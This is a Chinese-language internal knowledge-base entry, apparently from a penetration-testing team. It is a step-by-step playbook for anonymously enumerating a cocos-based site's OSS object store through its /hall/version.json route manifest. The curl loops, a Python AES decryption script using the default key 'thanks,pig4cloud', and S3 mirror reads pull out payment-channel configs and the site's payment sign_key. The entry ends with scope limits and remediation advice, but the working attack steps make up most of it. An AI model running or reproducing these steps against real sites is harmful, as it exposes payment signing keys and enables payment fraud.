# cocos 静态对象面：用 `/hall/version.json` 全量清单做定向枚举，零凭据直读站点级支付签名密钥

> 与既有条目的关系（先看这里，别重复劳动）：
> - **KB#795**（`oss-bucket-direct-finance-static-json-and-config-data-pig4cl`）：独立桶域名 `<rand>-<siteCode>-ppp.oss-accelerate.aliyuncs.com` 上的同一批 finance 对象 + pig4cloud 默认密钥 + S3 镜像桶明文 + 阴性对照。**核心利用已覆盖，直接复用**。
> - **KB#1259**：主站前端机（IP:端口）自身即对象面，Server 头是 CDN 厂商名，用 `ETag==md5` 判身份。
> - **本条新增的是「枚举来源」**：不需要字典、不需要猜键 —— 目标自己把 153 条 API 清单挂在 `/hall/version.json` 上，照清单拼 `<key>/default.json` 即可把命中率从「靠猜」提升到 ~30%。另附 `/.well-known/assetlinks.json`、`/pages/503/cocos/maintain-time.json` 两个附加泄露面与写面边界实测。

---

## 1 前置条件

- 零账号 / 零 Cookie / 零 token / 零签名 query —— 纯匿名只读 GET；
- **必须 HTTPS 直连且 `--noproxy '*'`**：本类 IP:端口若用 HTTP 明文会被前置 CDN 拦成 400；走平台代理会改写响应（最常见假阴性）；
- python3 + pycryptodome（仅解密需要；S3 镜像桶那侧是明文）；
- 串行 ≥1s，只读；不要 PUT/DELETE。

## 2 步骤一（本条关键）：先拿全量 API 清单

```bash
IP='https://<host>:<port>'
curl -sk --noproxy '*' -D - -o v1.json "$IP/hall/version.json"
curl -sk --noproxy '*' -o v2.json "$IP/hall/version_v2.json"
```

实测：

```
/hall/version.json     → 200 | 7801B | application/json | Server: AliyunOSS | x-oss-object-type: Normal
                         正文为 {"<API 路由>": "<版本时间戳>"} 映射，共 153 条，其中 118 条以 /hall/api/ 开头
/hall/version_v2.json  → 200 | 6921B | application/json | 同 153 条，值形如 {"ts":"1793…"}
```

```bash
python3 - <<'PY'
import json
j = json.load(open('v1.json'))
keys = [k for k in j if k.startswith('/hall/api/')]
print(len(j), len(keys))
open('keys.txt','w').write('\n'.join(keys))
PY
```

> 判据：`Server: AliyunOSS` + `x-oss-object-type: Normal` + `x-oss-request-id` 在场 + `application/json`。这三条一起出现说明命中的是**对象级静态件**，不是 SPA 回退。

## 3 步骤二：按清单定向枚举 `<key>/default.json`

```bash
while read -r k; do
  code=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}|%{size_download}' "$IP${k}/default.json")
  echo "$code $k"
  sleep 1
done < keys.txt | tee enum.txt
```

命中判据（三档分离，缺一不可）：

| 档 | 响应 |
|---|---|
| **命中** | `200` + `application/json` + 非 310B + `x-oss-object-type: Normal` |
| 未入桶（阴性对照） | `404` + `310B` + `text/html`（**固定 SPA 兜底页，逐字节同质**） |
| 打错主机 | 打主站前端域 → SPA 404/310B；打 api_domain 网关 → 404/9B `Not Found` |

实测命中率：118 条候选 → **35 条 200（29.7%）**，代表性命中：

```
200|20652  /hall/api/finance/payTypeV4/default.json
200|13164  /hall/api/finance/pay/payTypeSetting/default.json
200|11736  /hall/api/agent/promote/config/sensitiveData/default.json
200|4184   /hall/api/gohal/staffAllV3/default.json
200|40684  /hall/api/member/vipInfoUnLogin/default.json
200|79104  /hall/api/message/all/country/default.json
200|50048  /hall/api/active/category/default.json
200|236    /hall/api/finance/payCategoryChannelList/default.json
200|1964   /hall/api/yuebao/loan/setting/get/default.json
```

同批 83 条未命中全部 `404 / 310B / text/html`，**逐字节同质** ⇒ 对象级差异化放行，不是桶级通配 200。

**对象级身份判据（最强，排除 WAF 伪造 200）**：把正文 `md5sum` 与响应 `etag`（转小写去引号）、`content-md5`（base64 解码）三者比对，必须完全一致。实测 `payTypeV4` 三者均 `3eaeefb318c0f8bc8bb8758e02d4956e`。

## 4 步骤三：解密（pig4cloud 脚手架默认密钥）

密钥来源不是猜测：站点自己的前端 bundle 里 `window.cryptoDecrypt` / `OA.ossDecrypt` 直接硬编码 `b"thanks,pig4cloud"`。

```bash
python3 - <<'PY'
import base64, json
from Crypto.Cipher import AES
KEY = b"thanks,pig4cloud"          # AES-128-ECB
raw = open('payTypeV4.bin','rb').read().strip()
ct  = base64.b64decode(raw)
pt  = AES.new(KEY, AES.MODE_ECB).decrypt(ct)
p   = pt[-1]
assert 1 <= p <= 16 and pt[-p:] == bytes([p])*p     # PKCS7 严格成立
j = json.loads(pt[:-p])
print('siteCode=', j.get('siteCode'), 'payTypeCnt=', j['data']['payKind']['payTypeCnt'])
sk = j['data'].get('sign_key') or j['data'].get('signKey')
print('sign_key len=', len(sk), 'sha256[:10]=', __import__('hashlib').sha256(sk.encode()).hexdigest()[:10])
PY
```

实测（本条目标）：`ct=20652 → pt=20652-pad`，`pad` 严格成立，`siteCode=1338`，`payTypeCnt=30`，`payKind.id=120082`「在线存款」`charge_rate=1%`、`payCurrency=[CNY]`；`sign_key` 32 位（**原值按纪律不入库**，复测时用 sha256 前缀比对是否同值）。

同族实测 4 件的 `pad` 分别为 9 / 11 / 15 / 11，全部严格成立 ⇒ 不是碰巧。

**同一 sign_key 的交叉印证**：`payCategoryChannelList` 解出 `signKey` 同值，另带 `onlineOrderEffectiveTime=3600`、`channelAllocDimension=1`、`realInfoRule=1` —— 这四个值合起来就是「充值建单 / 回调签名」链路的完整参数语料。

## 5 步骤四：S3 镜像桶是明文（连解密都不用做）

```bash
S3='https://<rand>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com'
curl -sS --noproxy '*' -D - -o s3.json "$S3/hall/api/finance/payTypeV4/default.json"
```

实测：`HTTP/1.1 200`、`Server: AmazonS3`、`x-amz-server-side-encryption: AES256`、`content-length: 15485`、`application/json`，**正文是明文 JSON**，与步骤三解密结果**逐字节一致**、`sign_key` 同值。

⇒ 结论：所谓"加密"只是前端读取约定，不构成访问控制；即使不解密也能拿到同一份密钥。

## 6 附加泄露面（同主机，同一批静态件）

```bash
curl -sk --noproxy '*' "$IP/.well-known/assetlinks.json"        # Android 包名 + 签名证书 SHA256 指纹
curl -sk --noproxy '*' "$IP/pages/503/cocos/maintain-time.json" # 34KB 多语言停服公告
```

## 7 写面与列举边界（已实测证否，别浪费时间）

| 尝试 | 结果 |
|---|---|
| `PUT` / `DELETE` 任意已存在对象 | `403 AccessDenied` |
| `GET <obj>?acl` | `403` |
| `GET /?list-type=2&prefix=...` | 返回 SPA 首页（查询串被忽略），非列举 |
| `POST` | `405` |
| 12 个随机 `/cocos/qaRnd*.json` | 12/12 `404 / 310B / text/html` |
| 随机 `/hall/api/*/default.json` | 同样 `404 / 310B` |

⇒ **只读泄露**，未取得会话/写权限 ⇒ 结论严格限于「已知对象键」，**不得声称可列举或遍历全桶**。

## 8 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `400` | 用了 HTTP 明文；必须 HTTPS |
| 连接被改写成 403/502 | 走了代理；`--noproxy '*'` |
| 全 404 / 310B text/html | 打错到主站前端域（SPA 回落）；要打对象面主机 |
| 404 / 9B `Not Found` | 打到 api_domain 网关，该路由只存在于桶上 |
| 解密乱码 | key 用错；静态件是 pig4cloud 默认 `b"thanks,pig4cloud"`（AES-128-ECB），站点自签 sign key 是 AES-CBC 解不开 |
| 长度非 16 倍数 | body 带引号/换行/URL-safe 字符：先 `strip()`，再把 `-_` 换成 `+/`，补齐 `=` |
| `payListV5` 的 list 为空 | 正常（匿名态），真值从 V4 取 |
| `version.json` 404 | 该站点把清单换了路径（试 `version_v2.json`），或不是 cocos 系 |

## 9 影响与边界（诚实口径）

**成立**
- 零凭据读取站点级支付签名密钥 `sign_key`、30 条真实充值渠道（`payplatformid` + `charge_rate` + `weight` + 限额）、订单有效期、渠道分配维度与实名规则；
- 客服/工单配置（`gohal/staffAllV3`：坐席地址、Telegram 运营账号、四类工单 typeId）；
- Android 包名与签名证书指纹、停机公告等运营件；
- S3 镜像桶明文直读，跨桶逐字节互证。

**未成立**
- 未登录、未写入、未建单、未做任何资金操作；
- 未取得 shell / 管理员会话 / 写权限（PUT/DELETE 403、POST 405、?acl 403、列举不可用）；
- 未用解出的 `sign_key` 伪造回调（那需要单独授权与验证，不能由本条推定）。

## 10 修复建议

- 对象桶逐对象收口，或把静态件迁到需签名的私有桶（`?Expires&Signature`）；
- 不要把 `version.json` 这类内部 API 清单挂到匿名可读的对象面；
- 密钥不要用框架默认值 —— `b"thanks,pig4cloud"` 属公开常量，应从密钥管理服务注入并按站点隔离；
- 站点级 `sign_key` 不应落在可被前端直读的对象上；S3 镜像桶同样需要 ACL 收口。

## 11 溯源

task#259 / finding_id=4151（`finding_checks.verdict=verified`、`findings.status=confirmed`），2026-11-13。零账号/零 Cookie/零 token/零签名，`curl -sk --noproxy '*'` 直连；104–118 条 route 枚举、35 条命中；`ETag==正文md5` 与 12 个随机键 404/310B 共同证明对象级 ACL；写面 PUT/DELETE 403、POST 405、?acl 403。